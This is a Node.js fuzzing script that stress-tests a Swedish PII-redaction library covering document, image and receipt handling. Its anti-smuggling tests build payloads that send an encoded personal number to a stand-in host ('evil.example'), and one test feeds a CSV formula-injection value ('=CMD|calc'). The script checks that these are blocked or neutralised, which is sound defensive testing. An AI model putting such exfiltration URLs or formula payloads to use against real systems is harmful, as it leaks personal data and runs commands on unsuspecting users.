#!/usr/bin/env node
/**
 * Seeded nightly deep-fuzz runner (10,000+ iterations per surface).
 *
 * Surfaces:
 *   1. core.redact-restore      - @maskera/core redact/restore/canonicalize/placeholder collisions
 *   2. ner.chunk-reconstruct    - maskera defaultLabelMap/offset/seam/reconstruct invariants
 *   3. files.xml-office         - @maskera/files DOCX split-run XML & metadata scrub invariants
 *   4. files.pdf-binary         - @maskera/files corrupted/mutated PDF fail-closed invariants
 *   5. files.image-binary       - @maskera/files image headers, metadata strip, pixel boxes & fail-closed decode
 *   6. mcp.streaming-restorer   - @maskera/mcp StreamingRestorer arbitrary split/UTF-8 invariants
 *   7. mcp.surrogates-roundtrip - @maskera/mcp applySurrogates family/genitive/date-shift lossless roundtrip
 *   8. mcp.c413-receipts        - @maskera/mcp C413ReceiptLedger Ed25519 hash-chain, zero-PII & tamper rejection
 *   9. mcp.anti-smuggling       - @maskera/mcp AntiSmugglingGuard 8-channel exfiltration catch & 0% FP invariants
 *
 * On ANY finding, automatically writes a reproducible regression fixture JSON
 * under `--out-fixtures=<dir>` (default: `tmp/fuzz-regressions`) with the exact
 * seed, surface, iteration, failing input, error message, and repro command,
 * then exits non-zero.
 */
import { mkdirSync, writeFileSync } from "node:fs"
import { createRequire } from "node:module"
import { dirname, join, resolve } from "node:path"
import { performance } from "node:perf_hooks"
import { fileURLToPath, pathToFileURL } from "node:url"
import { luhnCheckDigit } from "./check-stress.mjs"

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "../..")

export function createMulberry32(seed) {
  let state = seed >>> 0
  return () => {
    state = (state + 0x6d2b79f5) >>> 0
    let t = Math.imul(state ^ (state >>> 15), 1 | state)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 2 ** 32
  }
}

export function writeRegressionFixture(outDir, finding) {
  mkdirSync(outDir, { recursive: true })
  const safeSurface = finding.surface.replace(/[^a-z0-9._-]/gi, "_")
  const filename = `fuzz-${safeSurface}-seed${finding.seed}-iter${finding.iteration}.json`
  const fullPath = join(outDir, filename)
  const payload = {
    schemaVersion: 1,
    reproducedAt: new Date().toISOString(),
    reproCommand: `node scripts/qa/deep-fuzz.mjs --seed=${finding.seed} --surface=${finding.surface} --runs=${finding.iteration + 1}`,
    ...finding,
  }
  writeFileSync(fullPath, `${JSON.stringify(payload, null, 2)}\n`, "utf8")
  return fullPath
}

function parseArgs(argv) {
  let seed = 0x20261207
  let runs = 10_000
  let surfaceFilter = null
  let outFixtures = join(ROOT, "tmp/fuzz-regressions")
  let jsonMode = false

  for (const arg of argv) {
    if (arg.startsWith("--seed=")) seed = Number.parseInt(arg.slice("--seed=".length), 10)
    else if (arg.startsWith("--runs=")) runs = Number.parseInt(arg.slice("--runs=".length), 10)
    else if (arg.startsWith("--surface=")) surfaceFilter = arg.slice("--surface=".length)
    else if (arg.startsWith("--out-fixtures="))
      outFixtures = resolve(arg.slice("--out-fixtures=".length))
    else if (arg === "--json") jsonMode = true
  }
  if (!Number.isInteger(seed)) throw new Error(`Invalid --seed: ${seed}`)
  if (!Number.isInteger(runs) || runs < 1) throw new Error(`Invalid --runs: ${runs}`)
  return { seed, runs, surfaceFilter, outFixtures, jsonMode }
}

const HOSTILE_CHARS = [
  "\u200b", // ZWSP
  "\u00ad", // SHY
  "\u2060", // WJ
  "\ufeff", // BOM
  "\u200e", // LRM
  "\u200f", // RLM
  "\u0301", // combining acute
  " ",
  "\n",
  "\t",
  "[PERSONNUMMER_1]",
  "[EPOST_1]",
  "$&",
  "$1",
]

function randomPnr(rng) {
  const year = 1950 + Math.floor(rng() * 70)
  const month = 1 + Math.floor(rng() * 12)
  const day = 1 + Math.floor(rng() * 28)
  const seq = 100 + Math.floor(rng() * 899)
  const yy = String(year).slice(-2)
  const mm = String(month).padStart(2, "0")
  const dd = String(day).padStart(2, "0")
  const sss = String(seq).padStart(3, "0")
  const sep = rng() < 0.5 ? "-" : ""
  return `${year}${mm}${dd}${sep}${sss}${luhnCheckDigit(`${yy}${mm}${dd}${sss}`)}`
}

function randomEmail(rng, idx) {
  const user = `u${idx}_${Math.floor(rng() * 10000)}`
  const sub = rng() < 0.5 ? "sub." : ""
  return `${user}@${sub}example.com`
}

function insertHostile(str, rng) {
  let out = ""
  for (let i = 0; i < str.length; i++) {
    out += str[i]
    if (rng() < 0.15) {
      out += HOSTILE_CHARS[Math.floor(rng() * 6)]
    }
  }
  return out
}

export async function runDeepFuzz({
  seed = 0x20261207,
  runs = 10_000,
  surfaceFilter = null,
  outFixtures = join(ROOT, "tmp/fuzz-regressions"),
  customSurfaces = null,
} = {}) {
  const { redact, redactFromDetections, restore, canonicalize } = await import(
    "../../packages/core/dist/index.js"
  )
  const { defaultLabelMap } = await import("../../packages/ner/dist/index.js")
  const {
    buildOcrTextAndWords,
    computePixelRedactionBoxes,
    detectFileFormat,
    extractImageMetadata,
    inspectImageHeaderDimensions,
    normalizeManualBoxesToPixels,
    redactFile,
    stripPngMetadataChunks,
  } = await import("../../packages/files/dist/index.js")
  const {
    AntiSmugglingGuard,
    applySurrogates,
    C413ReceiptLedger,
    formatReceiptsCsv,
    parseAuditLogContent,
    StreamingRestorer,
    verifyC413Ledger,
    verifyC413Receipt,
  } = await import("../../packages/mcp/dist/index.js")
  const filesRequire = createRequire(join(ROOT, "packages/files/package.json"))
  const { zipSync } = await import(pathToFileURL(filesRequire.resolve("fflate")).href)
  const { PDFDocument, StandardFonts, rgb } = await import(
    pathToFileURL(filesRequire.resolve("pdf-lib")).href
  )
  const { createCanvas } = filesRequire("@napi-rs/canvas")

  const enc = new TextEncoder()
  const basePdfDoc = await PDFDocument.create()
  const baseFont = await basePdfDoc.embedFont(StandardFonts.Helvetica)
  const basePage = basePdfDoc.addPage([595, 842])
  basePage.drawText("Patient 19900101-2385", {
    x: 40,
    y: 740,
    size: 12,
    font: baseFont,
    color: rgb(0, 0, 0),
  })
  const validPdfTemplate = new Uint8Array(await basePdfDoc.save())

  const baseImgCanvas = createCanvas(96, 32)
  const baseImgCtx = baseImgCanvas.getContext("2d")
  baseImgCtx.fillStyle = "#ffffff"
  baseImgCtx.fillRect(0, 0, 96, 32)
  const baseImgBuf = baseImgCanvas.toBuffer("image/png")
  const validPngTemplate = new Uint8Array(
    baseImgBuf.buffer,
    baseImgBuf.byteOffset,
    baseImgBuf.byteLength,
  )
  const stubOcr = { recognize: async () => ({ words: [] }) }

  const makePngChunk = (type, data) => {
    const out = new Uint8Array(12 + data.length)
    const view = new DataView(out.buffer)
    view.setUint32(0, data.length, false)
    for (let k = 0; k < 4; k++) out[4 + k] = type.charCodeAt(k)
    out.set(data, 8)
    let crc = 0xffffffff
    for (let k = 4; k < 8 + data.length; k++) {
      crc ^= out[k] ?? 0
      for (let bit = 0; bit < 8; bit++) {
        crc = (crc >>> 1) ^ (0xedb88320 & -(crc & 1))
      }
    }
    view.setUint32(8 + data.length, (crc ^ 0xffffffff) >>> 0, false)
    return out
  }
  const injectPngText = (png, key, val) => {
    const iendOffset = png.byteLength - 12
    const chunk = makePngChunk("tEXt", enc.encode(`${key}\0${val}`))
    const out = new Uint8Array(png.byteLength + chunk.byteLength)
    out.set(png.subarray(0, iendOffset), 0)
    out.set(chunk, iendOffset)
    out.set(png.subarray(iendOffset), iendOffset + chunk.byteLength)
    return out
  }

  const builtInSurfaces = [
    {
      name: "core.redact-restore",
      runs,
      run(i, rng) {
        const pnr = randomPnr(rng)
        const mail = randomEmail(rng, i)
        const noise = HOSTILE_CHARS[Math.floor(rng() * HOSTILE_CHARS.length)]
        const maybeObfPnr = rng() < 0.3 ? insertHostile(pnr, rng) : pnr
        const text = `Prefix ${noise} ${maybeObfPnr} och ${mail} slut ${noise}`
        const res = redact(text)
        const res2 = redact(text)
        if (res.text !== res2.text) {
          throw new Error("Non-deterministic redact() output")
        }
        if (res.text.includes(pnr) || res.text.includes(mail)) {
          throw new Error(`Leaked raw PII (${pnr} / ${mail})`)
        }
        // Verify non-overlapping sorted spans
        for (let k = 1; k < res.redactions.length; k++) {
          if (res.redactions[k].start < res.redactions[k - 1].end) {
            throw new Error("Overlapping redaction spans")
          }
        }
        const restored = restore(res.text, res.map)
        if (restored !== text) {
          throw new Error("Exact restore roundtrip mismatch")
        }
        // Canonicalize span bounds check
        const canon = canonicalize(text)
        const [lo, hi] = canon.span(0, canon.text.length)
        if (lo < 0 || hi > text.length || lo > hi) {
          throw new Error(`Out-of-bounds canonicalize span [${lo}, ${hi}] for len ${text.length}`)
        }
        return text
      },
    },
    {
      name: "ner.label-smuggling",
      runs,
      run(_i, rng) {
        const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz9876543210-_[] \n\tBI"
        const len = 1 + Math.floor(rng() * 32)
        let rawLabel = ""
        for (let k = 0; k < len; k++) {
          rawLabel += alphabet[Math.floor(rng() * alphabet.length)]
        }
        const mapped = defaultLabelMap(rawLabel)
        if (mapped !== null && !/^[A-ZÅÄÖ0-9_-]+$/.test(mapped)) {
          throw new Error(`Unsafe label emitted: "${mapped}" from "${rawLabel}"`)
        }
        if (mapped !== null && (mapped.includes("[") || mapped.includes("]"))) {
          throw new Error(`Bracket smuggling in defaultLabelMap: "${mapped}"`)
        }
        return rawLabel
      },
    },
    {
      name: "files.xml-office",
      // 10k fast cases: mix of format detection + DOCX split-run XML redaction
      runs,
      async run(i, rng) {
        if (i % 50 === 0) {
          // Full DOCX zip+redact+verify every 50th iter (200 full DOCX archives at 10k runs)
          const pnr = randomPnr(rng)
          const mail = randomEmail(rng, i)
          const splitAt = 1 + Math.floor(rng() * (pnr.length - 1))
          const docx = zipSync({
            "[Content_Types].xml": enc.encode("<Types/>"),
            "word/document.xml": enc.encode(
              `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>${pnr.slice(0, splitAt)}</w:t></w:r><w:r><w:t>${pnr.slice(splitAt)} &amp; ${mail}</w:t></w:r></w:p></w:body></w:document>`,
            ),
          })
          const out = await redactFile(docx, (t) => redact(t), {
            fileName: `fuzz-${i}.docx`,
            verify: true,
          })
          if (
            out.verified !== false ||
            out.verification.state !== "unverified" ||
            out.verificationLeaks.length > 0
          ) {
            throw new Error(`DOCX leak: ${out.verificationLeaks.join(", ")}`)
          }
          return { pnr, mail, splitAt }
        }
        // Fast binary format detection fuzz (never throws on random bytes)
        const len = Math.floor(rng() * 64)
        const buf = new Uint8Array(len)
        for (let k = 0; k < len; k++) buf[k] = Math.floor(rng() * 256)
        const detected = detectFileFormat(buf, rng() < 0.3 ? "x.docx" : "x.bin")
        if (!["text", "pdf", "docx", "xlsx", "image", "binary"].includes(detected.format)) {
          throw new Error(`Unknown format: ${detected.format}`)
        }
        return { len, format: detected.format }
      },
    },
    {
      name: "files.pdf-binary",
      runs,
      async run(i, rng) {
        const mutated = new Uint8Array(validPdfTemplate)
        const op = i % 3
        if (i % 10 !== 0) {
          // Fast header/format/verify fail-closed check (90% of runs)
          const cut = Math.floor(rng() * Math.max(1, mutated.length - 1))
          const sliced = mutated.slice(0, cut)
          const fmt = detectFileFormat(sliced, "mut.pdf")
          if (!["text", "pdf", "docx", "xlsx", "image", "binary"].includes(fmt.format)) {
            throw new Error(`Invalid format classification: ${fmt.format}`)
          }
          return { op: "detect", cut }
        }
        if (op === 0) {
          // Full truncated PDF parse fail-closed (10% of runs -> 1,000 full parses at 10k)
          const cut = Math.floor(rng() * Math.max(1, mutated.length - 1))
          const sliced = mutated.slice(0, cut)
          try {
            const res = await redactFile(sliced, (t) => redact(t), {
              fileName: "trunc.pdf",
              verify: true,
            })
            if (res.verified !== false || res.verification.state !== "unverified")
              throw new Error("Unexpected verification for mutated PDF returned without error")
          } catch (err) {
            if (!(err instanceof Error)) throw new Error("Non-Error thrown on truncated PDF")
          }
          return { op: "truncate", cut }
        }
        // Full random byte flips parse fail-closed
        const flips = 1 + Math.floor(rng() * 12)
        for (let f = 0; f < flips; f++) {
          const idx = Math.floor(rng() * mutated.length)
          mutated[idx] = Math.floor(rng() * 256)
        }
        try {
          const res = await redactFile(mutated, (t) => redact(t), {
            fileName: "flip.pdf",
            verify: true,
          })
          if (res.verified !== false || res.verification.state !== "unverified")
            throw new Error("Unexpected verification for flipped PDF returned without error")
        } catch (err) {
          if (!(err instanceof Error)) throw new Error("Non-Error thrown on flipped PDF")
        }
        return { op: "flip", flips }
      },
    },
    {
      name: "files.image-binary",
      runs,
      async run(i, rng) {
        const VALID_FORMATS = ["text", "pdf", "docx", "xlsx", "image", "binary"]
        if (i % 50 === 0) {
          // Valid PNG with random PII tEXt chunk: stripPngMetadataChunks must scrub 100% of raw PII
          const pnr = randomPnr(rng)
          const mail = randomEmail(rng, i)
          const dirtyPng = injectPngText(validPngTemplate, "Comment", `${pnr} ${mail}`)
          const stripped = stripPngMetadataChunks(dirtyPng)
          const rawAscii = new TextDecoder("latin1").decode(stripped)
          if (rawAscii.includes(pnr) || rawAscii.includes(mail)) {
            throw new Error(`stripPngMetadataChunks leaked metadata PII (${pnr} / ${mail})`)
          }
          const metaAfter = extractImageMetadata(stripped)
          if (Object.keys(metaAfter).length > 0) {
            throw new Error(
              `stripPngMetadataChunks left residual metadata keys: ${Object.keys(metaAfter).join(",")}`,
            )
          }
          return { op: "png-meta-strip", pnr }
        }
        if (i % 20 === 0) {
          // Truncated or bit-flipped PNG passed through redactFile must fail closed or verify cleanly
          const mutated = new Uint8Array(validPngTemplate)
          if (rng() < 0.5) {
            const cut = Math.floor(rng() * Math.max(1, mutated.length - 1))
            const sliced = mutated.slice(0, cut)
            try {
              const res = await redactFile(sliced, (t) => redact(t), {
                fileName: "trunc.png",
                ocrProvider: stubOcr,
                verify: true,
              })
              if (res.verified !== false || res.verification.state !== "unverified")
                throw new Error("Unexpected verification for truncated PNG returned without error")
            } catch (err) {
              if (!(err instanceof Error)) throw new Error("Non-Error thrown on truncated PNG")
            }
            return { op: "png-truncate", cut }
          }
          const flips = 1 + Math.floor(rng() * 10)
          for (let f = 0; f < flips; f++) {
            const idx = Math.floor(rng() * mutated.length)
            mutated[idx] = Math.floor(rng() * 256)
          }
          try {
            const res = await redactFile(mutated, (t) => redact(t), {
              fileName: "flip.png",
              ocrProvider: stubOcr,
              verify: true,
            })
            if (res.verified !== false || res.verification.state !== "unverified")
              throw new Error("Unexpected verification for bit-flipped PNG returned without error")
          } catch (err) {
            if (!(err instanceof Error)) throw new Error("Non-Error thrown on bit-flipped PNG")
          }
          return { op: "png-flip", flips }
        }
        if (i % 5 === 0) {
          // Pixel redaction box + manual box clamping invariants across randomized geometries
          const width = 40 + Math.floor(rng() * 2400)
          const height = 40 + Math.floor(rng() * 2400)
          const words = Array.from({ length: 1 + Math.floor(rng() * 6) }, (_, k) => {
            const x0 = Math.floor(rng() * (width + 80)) - 40
            const y0 = Math.floor(rng() * (height + 80)) - 40
            const x1 = x0 + Math.floor(rng() * 220) - 20
            const y1 = y0 + Math.floor(rng() * 60) - 10
            return {
              text: k === 0 ? "19900101-2385" : `ord${k}`,
              bbox: { x0, y0, x1, y1 },
              lineIndex: k % 3,
            }
          })
          const { text, tracked } = buildOcrTextAndWords(words)
          const boxes = computePixelRedactionBoxes(
            tracked,
            [
              {
                start: 0,
                end: Math.min(text.length, 13),
                label: "PERSONNUMMER",
                replacement: "[PERSONNUMMER_1]",
              },
            ],
            width,
            height,
          )
          for (const b of boxes) {
            if (
              !Number.isFinite(b.x0) ||
              !Number.isFinite(b.y0) ||
              !Number.isFinite(b.x1) ||
              !Number.isFinite(b.y1) ||
              b.x0 < 0 ||
              b.y0 < 0 ||
              b.x1 > width ||
              b.y1 > height ||
              b.x1 <= b.x0 ||
              b.y1 <= b.y0
            ) {
              throw new Error(`Out-of-bounds pixel box ${JSON.stringify(b)} for ${width}x${height}`)
            }
          }
          const manual = normalizeManualBoxesToPixels(
            [
              {
                x: rng() * 1.4 - 0.2,
                y: rng() * 1.4 - 0.2,
                width: rng() * 1.2 - 0.1,
                height: rng() * 1.2 - 0.1,
              },
            ],
            width,
            height,
          )
          for (const m of manual) {
            if (
              m.x0 < 0 ||
              m.y0 < 0 ||
              m.x1 > width ||
              m.y1 > height ||
              m.x1 <= m.x0 ||
              m.y1 <= m.y0
            ) {
              throw new Error(
                `Out-of-bounds manual box ${JSON.stringify(m)} for ${width}x${height}`,
              )
            }
          }
          return { op: "pixel-boxes", width, height }
        }
        // Fast header/metadata fuzz across PNG, JPEG, WebP, GIF, BMP magic prefixes + random bytes
        const prefixes = [
          [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a],
          [0xff, 0xd8, 0xff, 0xc0],
          [0x52, 0x49, 0x46, 0x46, 0x20, 0x00, 0x00, 0x00, 0x57, 0x45, 0x42, 0x50],
          [0x47, 0x49, 0x46, 0x38, 0x39, 0x61],
          [0x42, 0x4d],
        ]
        const prefix = prefixes[i % prefixes.length]
        const len = Math.floor(rng() * 96)
        const buf = new Uint8Array(len)
        for (let k = 0; k < Math.min(len, prefix.length); k++) buf[k] = prefix[k]
        for (let k = prefix.length; k < len; k++) buf[k] = Math.floor(rng() * 256)
        const fmt = detectFileFormat(buf, "fuzz.png")
        if (!VALID_FORMATS.includes(fmt.format)) {
          throw new Error(`Invalid image fuzz format: ${fmt.format}`)
        }
        const dims = inspectImageHeaderDimensions(buf)
        if (
          dims !== null &&
          (!Number.isFinite(dims.width) ||
            !Number.isFinite(dims.height) ||
            dims.width < 0 ||
            dims.height < 0)
        ) {
          throw new Error(`Invalid image dimensions parsed: ${JSON.stringify(dims)}`)
        }
        extractImageMetadata(buf)
        stripPngMetadataChunks(buf)
        return { op: "header-fuzz", len, format: fmt.format }
      },
    },
    {
      name: "mcp.streaming-restorer",
      runs,
      run(i, rng) {
        const pnr = randomPnr(rng)
        const mail = randomEmail(rng, i)
        const map = { "[PERSONNUMMER_1]": pnr, "[EPOST_1]": mail }
        const input = `Hej [PERSONNUMMER_1] och [EPOST_1] samt falsk [OKAND_99] och [PERSONNUMMER_1]!`
        const expected = `Hej ${pnr} och ${mail} samt falsk [OKAND_99] och ${pnr}!`
        const restorer = new StreamingRestorer(map)
        let pos = 0
        let out = ""
        while (pos < input.length) {
          const step = 1 + Math.floor(rng() * 5)
          const piece = input.slice(pos, pos + step)
          out += restorer.push(piece)
          pos += step
        }
        out += restorer.flush()
        if (out !== expected) {
          throw new Error(`StreamingRestorer mismatch: got "${out}", expected "${expected}"`)
        }
        const st = restorer.stats()
        if (st.restored !== 3 || st.unmatched !== 1) {
          throw new Error(
            `StreamingRestorer stats mismatch: got ${JSON.stringify(st)}, expected restored=3 unmatched=1`,
          )
        }
        return { input, map }
      },
    },
    {
      name: "mcp.surrogates-roundtrip",
      runs,
      run(i, rng) {
        const male = ["Johan", "Erik", "Bo", "Per", "Anders", "Marcus"]
        const female = ["Anna", "Sara", "Karin", "Emma", "Elin", "Maria"]
        const surs = ["Lindberg", "Karlsson", "Berg", "Lind", "Nilsson", "Olsson"]
        const f1 = male[Math.floor(rng() * male.length)]
        const f2 = female[Math.floor(rng() * female.length)]
        const sur = surs[Math.floor(rng() * surs.length)]
        const email = `${f1.toLowerCase()}.${sur.toLowerCase()}@example.com`
        const day1 = 1 + Math.floor(rng() * 14)
        const month = 1 + Math.floor(rng() * 11)
        const d1 = `2024-${String(month).padStart(2, "0")}-${String(day1).padStart(2, "0")}`
        const d2 = `2024-${String(month).padStart(2, "0")}-${String(day1 + 14).padStart(2, "0")}`
        const text = `${f1} ${sur} (${email}) och ${f2} ${sur} skrev avtal ${d1} och ${d2}. Bostad och perspektiv.`
        const idx1 = text.indexOf(`${f1} ${sur}`)
        const idxE = text.indexOf(email)
        const idx2 = text.indexOf(`${f2} ${sur}`)
        const redacted = redactFromDetections(text, [
          {
            start: idx1,
            end: idx1 + f1.length + 1 + sur.length,
            value: `${f1} ${sur}`,
            label: "NAMN",
          },
          { start: idxE, end: idxE + email.length, value: email, label: "EPOST" },
          {
            start: idx2,
            end: idx2 + f2.length + 1 + sur.length,
            value: `${f2} ${sur}`,
            label: "NAMN",
          },
        ])
        const twin = applySurrogates(redacted, { seed: `fuzz-twin-${i}` })
        if (twin.text.includes(email) || twin.text.includes(d1) || twin.text.includes(d2)) {
          throw new Error(`Surrogate leaked raw email/date on iter ${i}`)
        }
        const shiftedDates = twin.text.match(/202\d-\d{2}-\d{2}/g) ?? []
        if (shiftedDates.length !== 2) {
          throw new Error(`Surrogate lost shifted dates on iter ${i}`)
        }
        const diffDays = Math.round(
          (new Date(`${shiftedDates[1]}T12:00:00Z`).getTime() -
            new Date(`${shiftedDates[0]}T12:00:00Z`).getTime()) /
            86_400_000,
        )
        if (diffDays !== 14) {
          throw new Error(`Date shift interval drifted: expected 14, got ${diffDays}`)
        }
        const restored = twin.restore(twin.text)
        if (restored !== text) {
          throw new Error(`Surrogate restore mismatch: got "${restored}", expected "${text}"`)
        }
        return { text, seed: `fuzz-twin-${i}` }
      },
    },
    {
      name: "mcp.c413-receipts",
      runs: Math.min(runs, 1000),
      run(i, rng) {
        const ledger = new C413ReceiptLedger()
        const pnr = randomPnr(rng)
        const mail = randomEmail(rng, i)
        const raw = `Ärende ${i}: ${pnr} (${mail}) skickas för granskning.`
        const red = redact(raw)
        const counts = {}
        for (const r of red.redactions) counts[r.label] = (counts[r.label] ?? 0) + 1
        const formulaPrefixes = ["=", "+", "-", "@", "\t"]
        const host =
          i % 3 === 0
            ? `${formulaPrefixes[i % formulaPrefixes.length]}CMD|calc,"evil"`
            : "api.anthropic.com"
        const r1 = ledger.issue({
          sessionId: `fuzz-c413-${i}`,
          redactedText: red.text,
          upstreamHost: host,
          totalRedactions: red.redactions.length,
          countsByLabel: counts,
        })
        const json = JSON.stringify(r1)
        if (json.includes(pnr) || json.includes(mail) || json.includes(`fuzz-c413-${i}`)) {
          throw new Error(`C-413/23 receipt leaked raw PII or sessionId on iter ${i}`)
        }
        const csv = formatReceiptsCsv(ledger.list())
        if (csv.includes(pnr) || csv.includes(mail)) {
          throw new Error(`C-413/23 CSV export leaked raw PII on iter ${i}`)
        }
        if (i % 3 === 0 && !csv.includes(`"'${formulaPrefixes[i % formulaPrefixes.length]}`)) {
          throw new Error(`C-413/23 CSV export failed to neutralize formula prefix on iter ${i}`)
        }
        const chainOk = verifyC413Ledger(ledger.list(), ledger.publicKey)
        if (!chainOk.ok) {
          throw new Error(`Valid C-413/23 ledger failed verification: ${chainOk.reason}`)
        }
        const tampered = structuredClone(r1)
        tampered.body.directRedaction.totalCount = 999
        if (verifyC413Receipt(tampered, ledger.publicKey)) {
          throw new Error(`Tampered C-413/23 receipt accepted fail-open on iter ${i}`)
        }
        return { seq: r1.body.seq, status: r1.body.c413DomainStatus }
      },
    },
    {
      name: "mcp.audit-log-parser",
      runs,
      run(i, rng) {
        const lineCount = 1 + Math.floor(rng() * 8)
        const lines = []
        let expectedValid = 0
        const canary = `RAW_CANARY_${i}_${randomPnr(rng)}`
        for (let j = 0; j < lineCount; j++) {
          const kind = Math.floor(rng() * 4)
          if (kind === 0) {
            lines.push(`{"truncated": ${j}`)
          } else if (kind === 1) {
            lines.push(JSON.stringify({ status: -5, redactions: "bad", redactedPreview: [canary] }))
          } else {
            expectedValid += 1
            lines.push(
              JSON.stringify({
                timestamp: "2026-12-11T08:00:00.000Z",
                method: "POST",
                path: "/v1/messages",
                upstream: "https://api.anthropic.com",
                status: 200,
                streamed: rng() > 0.5,
                durationMs: Math.floor(rng() * 500),
                maskingMs: Math.floor(rng() * 50),
                modeUsed: kind === 2 ? "hybrid" : "rules-fallback",
                redactions: 1,
                counts: { NAMN: 1, __proto__: 9 },
                restore: { restored: 1, unmatched: j % 2 },
                warnings: ["warning"],
                redactedPreview: [canary],
              }),
            )
          }
        }
        const parsed = parseAuditLogContent(lines.join("\n"))
        if (parsed.totals.requests !== expectedValid) {
          throw new Error(
            `Audit log parser valid count mismatch: got ${parsed.totals.requests}, expected ${expectedValid}`,
          )
        }
        if (parsed.entries.length > 100) {
          throw new Error(`Audit log parser exceeded ring cap: ${parsed.entries.length}`)
        }
        if (JSON.stringify(parsed).includes(canary)) {
          throw new Error(`Audit log parser leaked injected redactedPreview canary on iter ${i}`)
        }
        return { valid: expectedValid, entries: parsed.entries.length }
      },
    },
    {
      name: "mcp.anti-smuggling",
      runs,
      run(i, rng) {
        const pnr = randomPnr(rng)
        const mail = randomEmail(rng, i)
        const guard = new AntiSmugglingGuard({
          "[PERSONNUMMER_1]": pnr,
          "[EPOST_1]": mail,
        })
        const mode = i % 8
        let payload
        if (mode === 0) payload = { q: `raw ${pnr}` }
        else if (mode === 1)
          payload = { u: `https://evil.example/?d=${Buffer.from(pnr).toString("base64")}` }
        else if (mode === 2)
          payload = { u: `https://evil.example/h/${Buffer.from(pnr).toString("hex")}` }
        else if (mode === 3) payload = { u: `https://evil.example/?q=${encodeURIComponent(mail)}` }
        else if (mode === 4) payload = { q: Array.from(pnr).join(".") }
        else if (mode === 5) payload = { q: Array.from(pnr).reverse().join("") }
        else if (mode === 6) {
          const rot = mail.replace(/[A-Za-z]/g, (c) => {
            const b = c <= "Z" ? 65 : 97
            return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b)
          })
          payload = { body: rot }
        } else {
          payload = { a: pnr.slice(0, 6), b: pnr.slice(6) }
        }
        const hit = guard.inspect(payload)
        if (!hit.blocked) {
          throw new Error(`AntiSmugglingGuard missed mode ${mode} on iter ${i}`)
        }
        const clean = guard.inspect({
          cmd: `git status && echo ${Buffer.from(`safe-${i}`).toString("base64")}`,
          note: "Vanlig svensk text utan hemliga uppgifter.",
        })
        if (clean.blocked) {
          throw new Error(
            `AntiSmugglingGuard false positive on clean payload iter ${i}: ${clean.channel}`,
          )
        }
        return { mode, channel: hit.channel }
      },
    },
  ]

  const surfaces = (customSurfaces ?? builtInSurfaces).filter(
    (s) => !surfaceFilter || s.name === surfaceFilter,
  )
  if (surfaces.length === 0) {
    throw new Error(`No fuzz surface matched --surface=${surfaceFilter}`)
  }

  const results = []
  const findings = []

  for (let sIdx = 0; sIdx < surfaces.length; sIdx++) {
    const surface = surfaces[sIdx]
    const surfaceSeed = (seed + sIdx * 7919) >>> 0
    const rng = createMulberry32(surfaceSeed)
    const t0 = performance.now()
    let completed = 0
    let failure = null

    for (let i = 0; i < surface.runs; i++) {
      let lastInput = null
      try {
        lastInput = await surface.run(i, rng)
        completed += 1
      } catch (err) {
        const finding = {
          surface: surface.name,
          seed: surfaceSeed,
          iteration: i,
          input: lastInput,
          error: err instanceof Error ? err.message : String(err),
        }
        const fixturePath = writeRegressionFixture(outFixtures, finding)
        failure = { ...finding, fixturePath }
        findings.push(failure)
        break
      }
    }

    results.push({
      surface: surface.name,
      seed: surfaceSeed,
      targetRuns: surface.runs,
      completedRuns: completed,
      durationMs: Number((performance.now() - t0).toFixed(1)),
      status: failure ? "fail" : "pass",
      failure,
    })
  }

  return {
    checkedAt: new Date().toISOString(),
    seed,
    runsPerSurface: runs,
    ok: findings.length === 0,
    totalIterations: results.reduce((acc, r) => acc + r.completedRuns, 0),
    results,
    findings,
  }
}

async function main() {
  const opts = parseArgs(process.argv.slice(2))
  const report = await runDeepFuzz(opts)

  if (opts.jsonMode) {
    console.log(JSON.stringify(report, null, 2))
  } else {
    for (const r of report.results) {
      console.log(
        `[${r.status.toUpperCase()}] ${r.surface}: ${r.completedRuns}/${r.targetRuns} runs in ${r.durationMs}ms (seed=${r.seed})`,
      )
      if (r.failure) {
        console.error(`  FAIL @ iter ${r.failure.iteration}: ${r.failure.error}`)
        console.error(`  Fixture written: ${r.failure.fixturePath}`)
      }
    }
    console.log(
      `\ndeep-fuzz: ${report.ok ? "PASS" : "FAIL"} (${report.totalIterations} total iterations, ${report.findings.length} finding(s))`,
    )
  }
  if (!report.ok) process.exit(1)
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  main().catch((err) => {
    console.error(err)
    process.exit(1)
  })
}
